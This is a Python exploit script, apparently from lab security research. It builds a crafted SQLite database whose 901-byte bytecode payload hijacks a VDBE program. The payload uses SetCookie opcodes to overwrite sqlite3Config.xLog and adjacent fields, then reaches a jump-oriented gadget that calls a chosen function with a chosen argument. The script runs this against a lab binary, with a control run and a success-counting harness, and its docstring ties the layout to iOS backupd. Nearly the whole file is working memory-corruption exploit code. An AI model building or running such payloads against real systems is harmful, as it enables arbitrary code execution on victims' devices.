#!/usr/bin/env python3
"""exp_xlog.py - lab end-to-end demo of the xLog route (agents/jop-callsite §0).

One VACUUM main INTO (READONLY, same path as backupd) with the *dynamic* SQL
payload montage (agents/jop-firstfree/gen_ff.py, 901-byte VdbeOp payload that
overwrites the aOp of the hijacked 8-opcode Vdbe, resumed at pc=4):

  slots 0..7  trampoline OP_Goto(8)
  slot  8     OP_SetCookie P1=2 P2=301 P3=bswap32(T-36)   pivot aData low32 -> T-36
  slots 9..  OP_SetCookie P1=2 P2=<dword> ...             write the xLog window at T
              (order: arg, fn, pLogArg, xLog last)
  last       OP_Halt P1=11                                -> sqlite3VdbeLogAbort
                                                          -> sqlite3_log -> xLog(pLogArg, 11, zMsg)
                                                          -> gadget([T+0x18], [T+0x20]) -> fn(arg)

T is the REAL &sqlite3Config.xLog of the lab binary (non-PIE, fixed); the fake
structure is the window itself: pLogArg = T, [T+0x18] = xTestCallback = fn,
[T+0x20] = bLocaltimeFault/pad = arg.  The lab binary is built with
xz_sim_brk.c so the heap shares high32 with the binary (as heap/dsc do on iOS
under the 0x1_... assumption), which makes the low32 pivot reach T.
"""
import argparse, os, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

ARG_DEFAULT = 0x1122334455667788


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def make_payload(T, gadget, target, arg, full=False):
    """Build the 901-byte payload.  Window dwords at T = &sqlite3Config.xLog:
         +0x00 xLog           (2 dwords)
         +0x08 pLogArg = T    (2 dwords)
         +0x10 mxMemdbSize    (2 dwords, default 0 in the lab build)
         +0x18 xTestCallback = target (fn)   (2 dwords)
         +0x20 bLocaltimeFault/pad = arg     (2 dwords)
       full=False: writes only the dwords not already 0 in the lab binary
       (9,8,7,6,3,2,0 -> 7 SetCookie, 9 opcodes after the trampoline).
       full=True : writes all 10 dwords (dwords 4,5=0 and 1=0 included),
       mirroring the 10-dword window of the Apple layout (T+0x10 cb1=0)."""
    dwords = [0] * 10
    dwords[0] = gadget & 0xffffffff
    dwords[1] = gadget >> 32
    dwords[2] = T & 0xffffffff
    dwords[3] = T >> 32
    dwords[6] = target & 0xffffffff
    dwords[7] = target >> 32
    dwords[8] = arg & 0xffffffff
    dwords[9] = arg >> 32
    # write order: everything else first, xLog pointer (dword 0) last
    order = [9, 8, 7, 6, 5, 4, 3, 2, 1, 0] if full else [9, 8, 7, 6, 3, 2, 0]
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for i in order:
        ops.append(op('SetCookie', p1=2, p2=i, p3=bswap32(dwords[i])))
    ops.append(op('Halt', p1=11))
    return mkprog.make_payload(ops), dwords, order


def run_control(tag='ctrl', trace=1):
    """Negative control: same montage, payload = trampoline Goto(8) + Halt(p1=11),
    no SetCookie at all (xLog stays NULL, nothing is written)."""
    ops = [op('Goto', p2=8) for _ in range(8)] + [op('Halt', p1=11)]
    pay = mkprog.make_payload(ops)
    ok, est, out = check_framing(pay)
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_XLOG_TRACE=str(trace), NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1')
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    print('=== %s (control: Halt p1=11, no write) exit=%d framing=%s' % (tag, p.returncode, ok))
    for l in (p.stdout + p.stderr).splitlines():
        if any(k in l for k in ('NBXLOG_', 'NBSEGV ', 'VACUUM main INTO', 'NBSETCOOKIE')):
            print(' ', l[:200])
    return p, ok


def run(tag='x1', arg=ARG_DEFAULT, call=1, trace=1, env_extra=None, full=False, quiet=False):
    pa = common.probe()
    T = pa['xlog']
    assert pa['plogarg'] == T + 8, (hex(pa['plogarg']), hex(T))
    assert pa['xtest'] == T + 0x18, (hex(pa['xtest']), hex(T))
    assert pa['blocal'] == T + 0x20, (hex(pa['blocal']), hex(T))
    gadget = pa['gadget']
    target = pa['target']
    assert (T >> 32) == 0 and (gadget >> 32) == 0, 'lab binary must be non-PIE (high32 0)'
    pay, dwords, order = make_payload(T, gadget, target, arg, full=full)
    ok, est, out = check_framing(pay)
    if not quiet:
        print('T(&sqlite3Config.xLog)=%#x pLogArg=%#x xTestCallback=%#x bLocaltime=%#x'
              % (T, pa['plogarg'], pa['xtest'], pa['blocal']))
        print('gadget=%#x target=%#x arg=%#x dwords=%s order=%s'
              % (gadget, target, arg, [hex(d) for d in dwords], order))
        print('nops_total=%d (trampoline 8 + %d opcodes + Halt) full=%s'
              % (8 + 1 + len(order) + 1, 1 + len(order), full))
        print('framing=%s est=%d outlen=%d' % (ok, est, len(out)))
    if not ok:
        print('WARNING: framing of the payload as built is NOT transparent')

    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    common.gen_pw.build(src, pay, 42, 1016, None)
    # gen_ff.build with NO SQL patch: keeps the payload block as built (literal
    # addresses) inside the same dynamic montage (ptxdyn / trigger / vtabs).
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_XLOG_TRACE=str(trace), NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    if call == 0:
        env['NB_JOP_CALL'] = '0'
    if env_extra:
        for k, v in env_extra.items():
            if v is None:
                env.pop(k, None)
            else:
                env[k] = str(v)
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('=== %s exit=%d' % (tag, p.returncode))
        keys = ('NBXLOG_LOG', 'NBXLOG_RENDER', 'NBXLOG_GADGET', 'NBXLOG_TARGET', 'NBXLOG_SUMMARY',
                'NBSEGV ', 'VACUUM main INTO')
        for l in (p.stdout + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:300])
    return p, pa, ok


def summarize(tag):
    """Extract the key facts of a run from its logs (for scripted repeats)."""
    err = open(os.path.join(common.HERE, 'logs', '%s.err' % tag)).read()
    out = open(os.path.join(common.HERE, 'logs', '%s.out' % tag)).read()
    d = {'exit_segv': 'NBSEGV ' in err}
    for l in (out + '\n' + err).splitlines():
        if l.startswith('NBXLOG_GADGET'):
            d['gadget'] = 1
        if 'NBXLOG_TARGET big' in l:
            d['big'] = l.split('x=')[1].split()[0]
        if 'NBXLOG_SUMMARY' in l:
            for k in ('gadget_hits', 'fn_big', 'fn_small'):
                d[k] = l.split(k + '=')[1].split()[0]
        if l.startswith('VACUUM main INTO'):
            d['vacuum'] = l
        if 'after write idx=0' in l:
            d['armed'] = 1
    return d


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('tag', nargs='?', default='x1')
    ap.add_argument('--arg', type=lambda x: int(x, 0), default=ARG_DEFAULT)
    ap.add_argument('--call', type=int, default=1)
    ap.add_argument('--trace', type=int, default=1)
    ap.add_argument('--full', action='store_true')
    ap.add_argument('--repeat', type=int, default=1)
    ap.add_argument('--control', action='store_true')
    a = ap.parse_args()
    if a.control:
        run_control(tag=a.tag, trace=a.trace)
    elif a.repeat > 1:
        import re
        res = []
        for k in range(a.repeat):
            tag = '%s_r%02d' % (a.tag, k)
            p, pa, ok = run(tag=tag, arg=a.arg, call=a.call, trace=0, full=a.full, quiet=True)
            d = summarize(tag)
            res.append(d)
            print('%s exit=%d ok=%s big=%s gadget_hits=%s fn_big=%s fn_small=%s segv=%s'
                  % (tag, p.returncode, ok, d.get('big'), d.get('gadget_hits'), d.get('fn_big'),
                     d.get('fn_small'), d.get('exit_segv')))
        good = sum(1 for d in res if d.get('big') and d.get('fn_big') == '1')
        print('SUMMARY %d/%d runs with fn(arg) called at gadget hit 1 (arg as chosen)'
              % (good, len(res)))
    else:
        run(tag=a.tag, arg=a.arg, call=a.call, trace=a.trace, full=a.full)
